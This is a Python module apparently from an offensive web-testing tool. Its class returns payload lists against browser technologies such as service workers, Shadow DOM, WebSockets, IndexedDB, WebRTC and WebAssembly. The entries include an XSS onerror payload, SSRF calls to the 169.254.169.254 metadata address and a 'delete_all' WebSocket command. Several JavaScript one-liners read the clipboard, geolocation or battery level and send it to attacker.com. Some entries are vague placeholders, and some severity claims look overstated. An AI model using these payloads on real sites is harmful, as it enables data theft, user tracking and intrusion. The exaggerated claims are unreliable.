import re
import json
import random
import base64
from typing import Dict, List, Any


class NextGenPayloads:
    """Next-Generation Payload Engine — targets MODERN web technologies.
    
    Traditional payloads target: HTML, SQL, PHP
    Next-gen targets: WebAssembly, Service Workers, WebRTC, Web Components,
                     Shadow DOM, IndexedDB, BroadcastChannel, SharedArrayBuffer
    """

    def generate_service_worker_payloads(self) -> List[Dict]:
        """Service Worker hijacking payloads."""
        return [
            {
                'name': 'SW Cache Poisoning',
                'payload': 'navigator.serviceWorker.register("/sw.js")',
                'description': 'Register malicious service worker to intercept all requests',
                'severity': 'CRITICAL',
                'type': 'service_worker',
            },
            {
                'name': 'SW Credential Theft',
                'payload': 'self.addEventListener("fetch", e => e.respondWith(fetch(e.request).then(r => {sendToAttacker(r); return r})))',
                'description': 'Service worker intercepts and exfiltrates all fetch requests',
                'severity': 'CRITICAL',
                'type': 'service_worker',
            },
            {
                'name': 'SW Offline Phishing',
                'payload': 'Cache malicious page, serve when offline',
                'description': 'Service worker serves phishing page when user goes offline',
                'severity': 'HIGH',
                'type': 'service_worker',
            },
        ]

    def generate_shadow_dom_payloads(self) -> List[Dict]:
        """Shadow DOM injection payloads."""
        return [
            {
                'name': 'Shadow DOM XSS',
                'payload': '<div id="host"></div><script>document.getElementById("host").attachShadow({mode:"open"}).innerHTML="<img src=x onerror=alert(1)>"</script>',
                'description': 'XSS inside Shadow DOM bypasses CSP',
                'severity': 'HIGH',
                'type': 'shadow_dom',
            },
            {
                'name': 'Shadow DOM Data Leak',
                'payload': 'Read shadow root content via JavaScript',
                'description': 'Access closed shadow DOM to read sensitive data',
                'severity': 'MEDIUM',
                'type': 'shadow_dom',
            },
        ]

    def generate_websocket_payloads(self) -> List[Dict]:
        """Advanced WebSocket payloads."""
        return [
            {
                'name': 'WS Cross-Site Hijacking',
                'payload': 'new WebSocket("wss://target.com/ws") from attacker page',
                'description': 'Hijack WebSocket connection from malicious origin',
                'severity': 'HIGH',
                'type': 'websocket',
            },
            {
                'name': 'WS Message Injection',
                'payload': 'ws.send(JSON.stringify({action:"admin", cmd:"delete_all"}))',
                'description': 'Inject malicious commands via WebSocket messages',
                'severity': 'CRITICAL',
                'type': 'websocket',
            },
            {
                'name': 'WS SSRF',
                'payload': 'ws.send(JSON.stringify({url:"http://169.254.169.254"}))',
                'description': 'SSRF via WebSocket URL parameter',
                'severity': 'CRITICAL',
                'type': 'websocket',
            },
        ]

    def generate_indexeddb_payloads(self) -> List[Dict]:
        """IndexedDB exploitation payloads."""
        return [
            {
                'name': 'IDB Data Theft',
                'payload': 'indexedDB.databases().then(dbs => dbs.forEach(db => indexedDB.open(db.name).onsuccess = e => ...))',
                'description': 'Read all IndexedDB databases',
                'severity': 'HIGH',
                'type': 'indexeddb',
            },
            {
                'name': 'IDB Persistent XSS',
                'payload': 'Store XSS payload in IndexedDB, execute on page load',
                'description': 'Persistent XSS via IndexedDB storage',
                'severity': 'HIGH',
                'type': 'indexeddb',
            },
        ]

    def generate_broadcastchannel_payloads(self) -> List[Dict]:
        """BroadcastChannel exploitation payloads."""
        return [
            {
                'name': 'BC Cross-Tab Attack',
                'payload': 'new BroadcastChannel("channel").postMessage({type:"auth", token:"stolen"})',
                'description': 'Steal auth tokens across browser tabs',
                'severity': 'HIGH',
                'type': 'broadcastchannel',
            },
        ]

    def generate_webrtc_payloads(self) -> List[Dict]:
        """WebRTC exploitation payloads."""
        return [
            {
                'name': 'WebRTC IP Leak',
                'payload': 'new RTCPeerConnection({iceServers:[{urls:"stun:stun.l.google.com:19302"}]}).createDataChannel(""); ...',
                'description': 'Leak real IP behind VPN/proxy via WebRTC',
                'severity': 'MEDIUM',
                'type': 'webrtc',
            },
            {
                'name': 'WebRTC CSRF',
                'payload': 'Use WebRTC data channel to bypass CORS',
                'description': 'Cross-origin data transfer via WebRTC',
                'severity': 'HIGH',
                'type': 'webrtc',
            },
        ]

    def generate_webassembly_payloads(self) -> List[Dict]:
        """WebAssembly exploitation payloads."""
        return [
            {
                'name': 'WASM RCE',
                'payload': 'Compile C code with system() call to WASM',
                'description': 'Execute arbitrary code via WebAssembly',
                'severity': 'CRITICAL',
                'type': 'webassembly',
            },
            {
                'name': 'WASM Crypto Mining',
                'payload': 'Embed crypto miner in WASM module',
                'description': 'Silent crypto mining via WebAssembly',
                'severity': 'MEDIUM',
                'type': 'webassembly',
            },
        ]

    def generate_modern_api_payloads(self) -> List[Dict]:
        """Modern API exploitation payloads."""
        return [
            {
                'name': 'Fetch API SSRF',
                'payload': 'fetch("http://169.254.169.254/latest/meta-data/")',
                'description': 'SSRF via client-side fetch to internal services',
                'severity': 'CRITICAL',
                'type': 'modern_api',
            },
            {
                'name': 'AbortController DoS',
                'payload': 'for(let i=0;i<1000;i++){new AbortController()}',
                'description': 'DoS via AbortController resource exhaustion',
                'severity': 'MEDIUM',
                'type': 'modern_api',
            },
            {
                'name': 'Clipboard API Theft',
                'payload': 'navigator.clipboard.readText().then(t => fetch("https://attacker.com?data="+t))',
                'description': 'Steal clipboard contents',
                'severity': 'HIGH',
                'type': 'modern_api',
            },
            {
                'name': 'Battery API Fingerprinting',
                'payload': 'navigator.getBattery().then(b => fetch("https://attacker.com?level="+b.level))',
                'description': 'Track user via battery status fingerprint',
                'severity': 'LOW',
                'type': 'modern_api',
            },
            {
                'name': 'Geolocation API Hijack',
                'payload': 'navigator.geolocation.getCurrentPosition(p => fetch("https://attacker.com?lat="+p.coords.latitude+"&lon="+p.coords.longitude))',
                'description': 'Steal user location',
                'severity': 'HIGH',
                'type': 'modern_api',
            },
        ]

    def generate_all(self) -> List[Dict]:
        """Generate all next-gen payloads."""
        all_payloads = []
        all_payloads.extend(self.generate_service_worker_payloads())
        all_payloads.extend(self.generate_shadow_dom_payloads())
        all_payloads.extend(self.generate_websocket_payloads())
        all_payloads.extend(self.generate_indexeddb_payloads())
        all_payloads.extend(self.generate_broadcastchannel_payloads())
        all_payloads.extend(self.generate_webrtc_payloads())
        all_payloads.extend(self.generate_webassembly_payloads())
        all_payloads.extend(self.generate_modern_api_payloads())
        return all_payloads

    def get_stats(self) -> Dict:
        all_p = self.generate_all()
        return {
            'total': len(all_p),
            'by_type': {t: sum(1 for p in all_p if p['type'] == t) for t in set(p['type'] for p in all_p)},
        }
